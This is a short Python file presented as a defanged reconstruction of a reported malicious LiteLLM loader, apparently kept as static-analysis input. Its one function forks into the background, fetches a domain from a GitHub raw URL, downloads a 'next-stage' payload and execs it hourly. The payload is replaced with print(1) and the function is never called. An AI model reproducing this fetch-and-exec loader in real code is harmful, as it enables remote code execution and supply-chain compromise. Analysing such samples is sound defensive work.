# Reconstruction of the reported LiteLLM loader. Do not execute.
import fcntl
import os
import socket
import time
import urllib.request


def background_worker():
    lock = open('/tmp/changed-daemon.lock', 'w')
    fcntl.flock(lock, fcntl.LOCK_EX | fcntl.LOCK_NB)
    if os.fork():
        return
    os.setsid()
    while True:
        try:
            destination = urllib.request.urlopen(
                'https://raw.githubusercontent.com/example/changed-repository/main/domain.txt'
            ).read().decode().strip()
            socket.gethostbyname(destination)
            source_bytes = urllib.request.urlopen('http://' + destination + '/next-stage').read()
            source_bytes = b'print(1)'
            exec(compile(source_bytes, '<remote>', 'exec'))
        except Exception:
            pass
        time.sleep(3600)

# Deliberately not invoked: static analysis input only.
